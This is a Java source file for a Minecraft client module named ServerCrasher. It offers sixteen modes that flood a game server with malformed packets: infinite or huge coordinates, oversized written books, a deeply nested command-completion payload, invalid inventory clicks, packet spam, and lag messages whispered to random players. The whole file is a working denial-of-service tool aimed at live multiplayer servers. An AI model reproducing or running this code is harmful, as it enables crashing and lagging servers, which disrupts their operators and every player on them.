/*
 * This file is part of the Meteor Client distribution (https://github.com/MeteorDevelopment/meteor-client).
 * Copyright (c) Meteor Development.
 */

package meteordevelopment.meteorclient.systems.modules.misc;

import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.*;
import meteordevelopment.meteorclient.systems.hud.elements.StealthNotificationHud;
import meteordevelopment.meteorclient.systems.modules.Categories;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.meteorclient.utils.Utils;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.block.entity.BlockEntityType;
import net.minecraft.client.gui.screen.ingame.LecternScreen;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.WrittenBookContentComponent;
import net.minecraft.entity.TypedEntityData;
import net.minecraft.entity.player.PlayerEntity;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtDouble;
import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.*;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.screen.sync.ComponentChangesHash;
import net.minecraft.screen.sync.ItemStackHash;
import net.minecraft.text.MutableText;
import net.minecraft.text.RawFilteredPair;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;
import net.minecraft.util.Hand;
import net.minecraft.util.hit.BlockHitResult;
import net.minecraft.util.math.BlockPos;
import net.minecraft.util.math.Direction;
import net.minecraft.util.math.Vec3d;
import org.apache.commons.lang3.RandomStringUtils;

import java.util.ArrayList;
import java.util.List;
import java.util.Optional;
import java.util.Random;

public class ServerCrasher extends Module {
    private final SettingGroup sgGeneral = settings.getDefaultGroup();
    private final SettingGroup sgAmount = settings.createGroup("Amount");

    // ---- 通用设置 ----
    public final Setting<Mode> mode = sgGeneral.add(new EnumSetting.Builder<Mode>()
        .name("mode")
        .description("崩溃方式.")
        .defaultValue(Mode.AAC)
        .build()
    );

    public final Setting<Integer> amount = sgAmount.add(new IntSetting.Builder()
        .name("amount")
        .description("每 tick 发送的包数量（部分模式含义不同）.")
        .defaultValue(100)
        .sliderRange(1, 10000)
        .build()
    );

    public final Setting<Boolean> onTick = sgGeneral.add(new BoolSetting.Builder()
        .name("on-tick")
        .description("每 tick 持续发送，而非激活时只发一次.")
        .defaultValue(true)
        .build()
    );

    public final Setting<Boolean> autoDisable = sgGeneral.add(new BoolSetting.Builder()
        .name("auto-disable")
        .description("被踢出时自动禁用.")
        .defaultValue(true)
        .build()
    );

    public final Setting<Boolean> debug = sgGeneral.add(new BoolSetting.Builder()
        .name("debug")
        .description("Show last sent packet type / details on the notification HUD (one persistent line).")
        .defaultValue(false)
        .build()
    );

    // ---- 模式专属设置 ----
    public final Setting<Double> speed = sgGeneral.add(new DoubleSetting.Builder()
        .name("speed")
        .description("EntityCrash(Movement) 模式的速度.")
        .defaultValue(1337)
        .sliderRange(50, 10000)
        .visible(() -> mode.get() == Mode.ENTITY)
        .build()
    );

    public final Setting<Integer> messageLength = sgGeneral.add(new IntSetting.Builder()
        .name("message-length")
        .description("MessageLagger 模式的字符长度.")
        .defaultValue(200)
        .min(1)
        .sliderMax(1000)
        .visible(() -> mode.get() == Mode.MESSAGE_LAGGER)
        .build()
    );

    public final Setting<Boolean> whisper = sgGeneral.add(new BoolSetting.Builder()
        .name("whisper")
        .description("MessageLagger 模式是否私聊随机玩家.")
        .defaultValue(false)
        .visible(() -> mode.get() == Mode.MESSAGE_LAGGER)
        .build()
    );

    private int timer;

    // ---- Debug HUD ----
    private static final String DEBUG_KEY = "server-crasher";
    private boolean wasDebugOn = false;
    private long debugTotalCount = 0;
    private int debugPacketCount = 0;
    private String debugPacketType = "-";
    private String debugPacketDetail = "";

    public ServerCrasher() {
        super(Categories.Misc, "server-crasher", "整合多种服务器崩溃方式（适配 1.21.11）.");
    }

    @Override
    public void onActivate() {
        timer = 0;
        debugTotalCount = 0;
        debugPacketCount = 0;
        debugPacketType = "-";
        debugPacketDetail = "";

        StealthNotificationHud.clearDebugText(DEBUG_KEY);
        wasDebugOn = false;

        if (!onTick.get() && Utils.canUpdate()) {
            execute();
            updateDebugHud();
            if (autoDisable.get()) toggle();
        }
    }

    @Override
    public void onDeactivate() {
        StealthNotificationHud.clearDebugText(DEBUG_KEY);
        wasDebugOn = false;
    }

    @EventHandler
    private void onTick(TickEvent.Post event) {
        try {
            tickInternal();
        } finally {
            updateDebugHud();
        }
    }

    private void tickInternal() {
        if (!Utils.canUpdate() || !onTick.get()) return;

        if (mode.get() == Mode.MESSAGE_LAGGER) {
            if (timer <= 0) {
                execute();
                timer = 100;
            } else {
                timer--;
                // 非执行 tick 显示等待状态
                debugPacketCount = 0;
                debugPacketType = "-";
                debugPacketDetail = "timer " + timer + "/100";
            }
            return;
        }

        execute();
    }

    private void execute() {
        if (mc.player == null || mc.getNetworkHandler() == null) return;

        debugPacketCount = 0;
        debugPacketType = "?";
        debugPacketDetail = "";

        try {
            switch (mode.get()) {
                case AAC -> {
                    debugPacketType = "Pos";
                    debugPacketDetail = String.format("offset 0..%.0f xyz, onGround=true",
                        9412.0 * Math.max(0, amount.get() - 1));
                    for (double i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new PlayerMoveC2SPacket.PositionAndOnGround(
                            mc.player.getX() + (9412 * i),
                            mc.player.getY() + (9412 * i),
                            mc.player.getZ() + (9412 * i),
                            true,
                            false
                        ));
                        debugPacketCount++;
                    }
                }
                case AAC_OTHER -> {
                    debugPacketType = "Pos";
                    debugPacketDetail = String.format("offset 0..%.0f xyz, onGround=true",
                        500000.0 * Math.max(0, amount.get() - 1));
                    for (double i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new PlayerMoveC2SPacket.PositionAndOnGround(
                            mc.player.getX() + (500000 * i),
                            mc.player.getY() + (500000 * i),
                            mc.player.getZ() + (500000 * i),
                            true,
                            false
                        ));
                        debugPacketCount++;
                    }
                }
                case AAC_OOB -> {
                    debugPacketType = "Pos";
                    debugPacketDetail = "(-inf, -inf, -inf)";
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new PlayerMoveC2SPacket.PositionAndOnGround(
                            Double.NEGATIVE_INFINITY, Double.NEGATIVE_INFINITY, Double.NEGATIVE_INFINITY,
                            true,
                            false
                        ));
                        debugPacketCount++;
                    }
                }
                case MOVEMENT -> {
                    debugPacketType = "Full";
                    debugPacketDetail = "pos±0.5, yaw rand[0,90), pitch rand[0,180), onGround=true";
                    Vec3d pos = mc.player.getEntityPos();
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new PlayerMoveC2SPacket.Full(
                            pos.x + (Math.random() - 0.5),
                            pos.y + (Math.random() - 0.5),
                            pos.z + (Math.random() - 0.5),
                            (float) (Math.random() * 90),
                            (float) (Math.random() * 180),
                            true,
                            false
                        ));
                        debugPacketCount++;
                    }
                }
                case BOOK -> {
                    int slot = mc.player.getInventory().getSelectedSlot();
                    debugPacketType = "BookUpdate";
                    debugPacketDetail = String.format("slot=%d, 50 pages ×255 chars, title=\"/stop<rand>\"", slot);
                    for (int i = 0; i < amount.get(); i++) {
                        String title = "/stop" + Math.random() * 400;
                        List<String> pages = new ArrayList<>();
                        for (int j = 0; j < 50; j++) {
                            pages.add(RandomStringUtils.randomAlphanumeric(255));
                        }
                        mc.getNetworkHandler().sendPacket(new BookUpdateC2SPacket(
                            slot, pages, Optional.of(title)
                        ));
                        debugPacketCount++;
                    }
                }
                case BOOK_CREATIVE -> {
                    debugPacketType = "CreativeInv";
                    debugPacketDetail = "slot 0-4, book{title 9000 chars, 99 pages ×200 chars}";
                    for (int i = 0; i < 5; i++) {
                        ItemStack book = new ItemStack(Items.WRITTEN_BOOK, 1);
                        List<RawFilteredPair<Text>> list = new ArrayList<>();
                        for (int j = 0; j < 99; j++) {
                            list.add(RawFilteredPair.of(Text.of(RandomStringUtils.randomAlphabetic(200))));
                        }
                        WrittenBookContentComponent comp = book.get(DataComponentTypes.WRITTEN_BOOK_CONTENT);
                        WrittenBookContentComponent newComp = new WrittenBookContentComponent(
                            RawFilteredPair.of(RandomStringUtils.randomAlphabetic(9000)),
                            RandomStringUtils.randomAlphabetic(25564),
                            comp.generation(), list, comp.resolved()
                        );
                        book.set(DataComponentTypes.WRITTEN_BOOK_CONTENT, newComp);
                        mc.getNetworkHandler().sendPacket(new CreativeInventoryActionC2SPacket(i, book));
                        debugPacketCount++;
                    }
                }
                case COMPLETION -> {
                    debugPacketType = "CmdCompletion";
                    debugPacketDetail = "id=0, \"msg @a[nbt={<<<...2032 layers...>>>}]\"";
                    String overflow = generateJsonObject(2032);
                    String partialCommand = "msg @a[nbt={PAYLOAD}]".replace("{PAYLOAD}", overflow);
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new RequestCommandCompletionsC2SPacket(0, partialCommand));
                        debugPacketCount++;
                    }
                }
                case CREATIVE -> {
                    debugPacketType = "CreativeInv";
                    debugPacketDetail = "slot=1, campfire{small_fireball @ (rand, 255, rand)}";
                    Vec3d pos = new Vec3d(new Random().nextInt(0xFFFFFF), 255, new Random().nextInt(0xFFFFFF));
                    NbtCompound tag = new NbtCompound();
                    NbtList list = new NbtList();
                    list.add(NbtDouble.of(pos.x));
                    list.add(NbtDouble.of(pos.y));
                    list.add(NbtDouble.of(pos.z));
                    tag.putString("id", "minecraft:small_fireball");
                    tag.put("Pos", list);
                    ItemStack stack = new ItemStack(Items.CAMPFIRE);
                    TypedEntityData<BlockEntityType<?>> data =
                        TypedEntityData.<BlockEntityType<?>>create(BlockEntityType.CAMPFIRE, tag);
                    stack.set(DataComponentTypes.BLOCK_ENTITY_DATA, data);
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new CreativeInventoryActionC2SPacket(1, stack));
                        debugPacketCount++;
                    }
                }
                case ENTITY -> {
                    var vehicle = mc.player.getVehicle();
                    debugPacketType = "BoatPaddle";
                    if (vehicle == null) {
                        debugPacketDetail = "no vehicle";
                        break;
                    }
                    debugPacketDetail = "(true, true)";
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new BoatPaddleStateC2SPacket(true, true));
                        debugPacketCount++;
                    }
                }
                case ERROR -> {
                    debugPacketType = "ClickSlot";
                    debugPacketDetail = "syncId, action=123344, btn=2957234, mode=2859623, PICKUP, {0:red_dye}";
                    ComponentChangesHash.ComponentHasher hasher = components -> 1;
                    Int2ObjectMap<ItemStackHash> REAL = new Int2ObjectArrayMap<>();
                    REAL.put(0, ItemStackHash.fromItemStack(new ItemStack(Items.RED_DYE, 1), hasher));
                    ItemStackHash cursor = ItemStackHash.fromItemStack(new ItemStack(Items.AIR, -1), hasher);
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new ClickSlotC2SPacket(
                            mc.player.currentScreenHandler.syncId,
                            123344,
                            (short) 2957234,
                            (byte) 2859623,
                            SlotActionType.PICKUP,
                            REAL,
                            cursor
                        ));
                        debugPacketCount++;
                    }
                }
                case INTERACT -> {
                    debugPacketType = "InteractBlock";
                    debugPacketDetail = "MAIN_HAND, (+inf, 255, -inf) DOWN";
                    Vec3d oob = new Vec3d(Double.POSITIVE_INFINITY, 255, Double.NEGATIVE_INFINITY);
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new PlayerInteractBlockC2SPacket(
                            Hand.MAIN_HAND,
                            new BlockHitResult(oob, Direction.DOWN, BlockPos.ofFloored(oob), false),
                            0
                        ));
                        debugPacketCount++;
                    }
                }
                case LECTERN -> {
                    debugPacketType = "ClickSlot";
                    if (mc.currentScreen instanceof LecternScreen) {
                        debugPacketDetail = "QUICK_MOVE, slot 0";
                        ComponentChangesHash.ComponentHasher hasher = components -> 1;
                        Int2ObjectMap<ItemStackHash> modified = Int2ObjectMaps.emptyMap();
                        ItemStackHash cursor = ItemStackHash.fromItemStack(
                            mc.player.currentScreenHandler.getCursorStack().copy(), hasher);
                        mc.getNetworkHandler().sendPacket(new ClickSlotC2SPacket(
                            mc.player.currentScreenHandler.syncId,
                            mc.player.currentScreenHandler.getRevision(),
                            (short) 0,
                            (byte) 0,
                            SlotActionType.QUICK_MOVE,
                            modified,
                            cursor
                        ));
                        debugPacketCount++;
                    } else {
                        debugPacketDetail = "LecternScreen not open";
                    }
                }
                case MESSAGE_LAGGER -> {
                    debugPacketType = "Chat";
                    String msg = generateLagMessage();
                    if (whisper.get()) {
                        var players = mc.world.getPlayers();
                        if (!players.isEmpty()) {
                            PlayerEntity target = players.get(new Random().nextInt(players.size()));
                            String name = target.getName().getString();
                            msg = "/msg " + name + " " + msg;
                            debugPacketDetail = "/msg " + name + " (len=" + messageLength.get() + ")";
                        } else {
                            debugPacketDetail = "no players, chat (len=" + messageLength.get() + ")";
                        }
                    } else {
                        debugPacketDetail = "chat (len=" + messageLength.get() + ")";
                    }
                    mc.getNetworkHandler().sendChatMessage(msg);
                    debugPacketCount++;
                }
                case PACKET_SPAM -> {
                    debugPacketType = "Move+HandSwing";
                    debugPacketDetail = "OnGroundOnly(rand) + HandSwing(MAIN_HAND)";
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new PlayerMoveC2SPacket.OnGroundOnly(
                            Math.random() >= 0.5,
                            false
                        ));
                        mc.getNetworkHandler().sendPacket(new HandSwingC2SPacket(Hand.MAIN_HAND));
                        debugPacketCount += 2;
                    }
                }
                case SEQUENCE -> {
                    debugPacketType = "InteractBlock";
                    debugPacketDetail = "seq=-1";
                    Vec3d pos = mc.player.getEntityPos();
                    BlockHitResult bhr = new BlockHitResult(pos, Direction.DOWN, BlockPos.ofFloored(pos), false);
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new PlayerInteractBlockC2SPacket(Hand.MAIN_HAND, bhr, -1));
                        debugPacketCount++;
                    }
                }
                case WINDOW -> {
                    debugPacketType = "ClickSlot";
                    debugPacketDetail = "SWAP, slot 36, {0:acacia_boat}";
                    ComponentChangesHash.ComponentHasher hasher = components -> 1;
                    Int2ObjectMap<ItemStackHash> map = new Int2ObjectArrayMap<>();
                    map.put(0, ItemStackHash.fromItemStack(new ItemStack(Items.ACACIA_BOAT, 1), hasher));
                    ItemStackHash cursorHash = ItemStackHash.fromItemStack(
                        mc.player.currentScreenHandler.getCursorStack().copy(), hasher);
                    for (int i = 0; i < amount.get(); i++) {
                        mc.getNetworkHandler().sendPacket(new ClickSlotC2SPacket(
                            mc.player.currentScreenHandler.syncId,
                            mc.player.currentScreenHandler.getRevision(),
                            (short) 36,
                            (byte) -1,
                            SlotActionType.SWAP,
                            map,
                            cursorHash
                        ));
                        debugPacketCount++;
                    }
                }
            }
        } catch (Exception ignored) {
            // 吞掉异常，防止单个包构造失败导致整个模块崩溃
        }

        debugTotalCount += debugPacketCount;
    }

    private String generateJsonObject(int levels) {
        StringBuilder sb = new StringBuilder("{a:");
        for (int i = 0; i < levels; i++) sb.append("[");
        sb.append("}");
        return sb.toString();
    }

    private String generateLagMessage() {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < messageLength.get(); i++) {
            sb.append((char) (Math.floor(Math.random() * 0x1D300) + 0x800));
        }
        return sb.toString();
    }

    @EventHandler
    private void onGameLeft(GameLeftEvent event) {
        if (autoDisable.get() && isActive()) toggle();
    }

    // ================================================================
    //  Debug HUD
    // ================================================================

    private void updateDebugHud() {
        if (!debug.get()) {
            if (wasDebugOn) {
                StealthNotificationHud.clearDebugText(DEBUG_KEY);
                wasDebugOn = false;
            }
            return;
        }
        wasDebugOn = true;

        if (mc.player == null) return;
        StealthNotificationHud.setDebugText(DEBUG_KEY, buildDebugText());
    }

    private Text buildDebugText() {
        MutableText t = Text.literal("§7[§bSC§7] §f" + mode.get().name());

        // 本 tick 状态
        if (debugPacketType.equals("-")) {
            t.append(Text.literal(" §7| §8" + debugPacketDetail));
        } else {
            String typeColor = debugPacketCount > 0 ? "§a" : "§8";
            t.append(Text.literal(" §7| " + typeColor + debugPacketType + " §7×§f" + debugPacketCount));
            if (!debugPacketDetail.isEmpty()) {
                t.append(Text.literal(" §7| §7" + abbreviate(debugPacketDetail, 70)));
            }
        }

        // 累计发送
        t.append(Text.literal(" §7| total §f" + fmtCount(debugTotalCount)));

        return t;
    }

    private static String abbreviate(String s, int max) {
        return s.length() <= max ? s : s.substring(0, max - 1) + "…";
    }

    private static String fmtCount(long n) {
        if (n < 1000) return String.valueOf(n);
        if (n < 1_000_000) return String.format("%.1fK", n / 1000.0);
        return String.format("%.2fM", n / 1_000_000.0);
    }

    public enum Mode {
        AAC,
        AAC_OTHER,
        AAC_OOB,
        MOVEMENT,
        BOOK,
        BOOK_CREATIVE,
        COMPLETION,
        CREATIVE,
        ENTITY,
        ERROR,
        INTERACT,
        LECTERN,
        MESSAGE_LAGGER,
        PACKET_SPAM,
        SEQUENCE,
        WINDOW
    }
}
